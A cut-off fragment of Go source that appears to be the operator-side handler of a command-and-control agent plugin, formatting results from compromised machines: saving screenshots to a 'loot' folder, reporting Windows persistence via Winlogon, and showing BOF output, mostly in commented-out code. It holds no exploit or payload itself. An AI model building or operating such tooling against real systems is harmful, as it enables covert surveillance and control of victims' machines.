		// 	// cmd := getString(outputData, "command")
		// 	res := getString(outputData, "res")
		// 	consoleOutput = fmt.Sprintf("%s\n", res)
		// case "screenshot":
		// 	cmd := getString(outputData, "command")
		// 	bytes := getString(outputData, "bytes")

		// 	currentUser, _ := user.Current()

		// 	// username := currentUser.Username
		// 	// fmt.Printf("Current User: %s\n", username)

		// 	homeDir := currentUser.HomeDir

		// 	targetDir := filepath.Join(homeDir, "loot")

		// 	err := os.MkdirAll(targetDir, 0755)
		// 	fileName := fmt.Sprintf("screenshot_%d.jpg", time.Now().Unix())
		// 	finalPath := filepath.Join(targetDir, fileName)
		// 	decodesData, _ := base64.StdEncoding.DecodeString(bytes)
		// 	err = os.WriteFile(finalPath, decodesData, 0644)
		// 	if err != nil {
		// 		fmt.Println("Lỗi khi lưu file vào đường dẫn:", err)
		// 	} else {
		// 		fmt.Printf("File đã được lưu thành công tại: %s\n", finalPath)
		// 	}
		// 	consoleOutput = fmt.Sprintf("Running command: %s\n Results: %s\n ", cmd, "successful")
		// case "persis":
		// 	command := getString(outputData, "command")
		// 	path := getString(outputData, "path")
		// 	consoleOutput = fmt.Sprintf("Command %s was executed at path %s\n. Program has registed in compromised system\n", command, path)
		// case "persis-winlogon":
		// 	command := getString(outputData, "command")
		// 	path := getString(outputData, "path")
		// 	consoleOutput = fmt.Sprintf("Command %s was executed at path %s\n. In compromised system with winlogon\n", command, path)
		// case "execute-bof":
		// 	// command := getString(outputData, "command")
		// 	typee := getString(outputData, "type")
		// 	out := getString(outputData, "out")
		// 	consoleOutput = fmt.Sprintf("[+] BOF Output - Type %s ]: %s \n", typee, out)
		default:
			if errMsg := getString(outputData, "error"); errMsg != "" {
				consoleOutput = fmt.Sprintf("Error: %s", errMsg)
			} else {
				// Show raw JSON output for unknown commands
				jsonBytes, _ := json.MarshalIndent(outputData, "", "  ")
				consoleOutput = string(jsonBytes)
			}
		}

		// Output to agent console
		Ts.TsAgentConsoleOutput(agentData.Id, adaptix.MESSAGE_SUCCESS, consoleOutput, "", true)
	}

	/// END CODE

	// for _, task := range outTasks {
	// 	Ts.TsTaskUpdate(agentData.Id, task)
	// }

	return nil
}
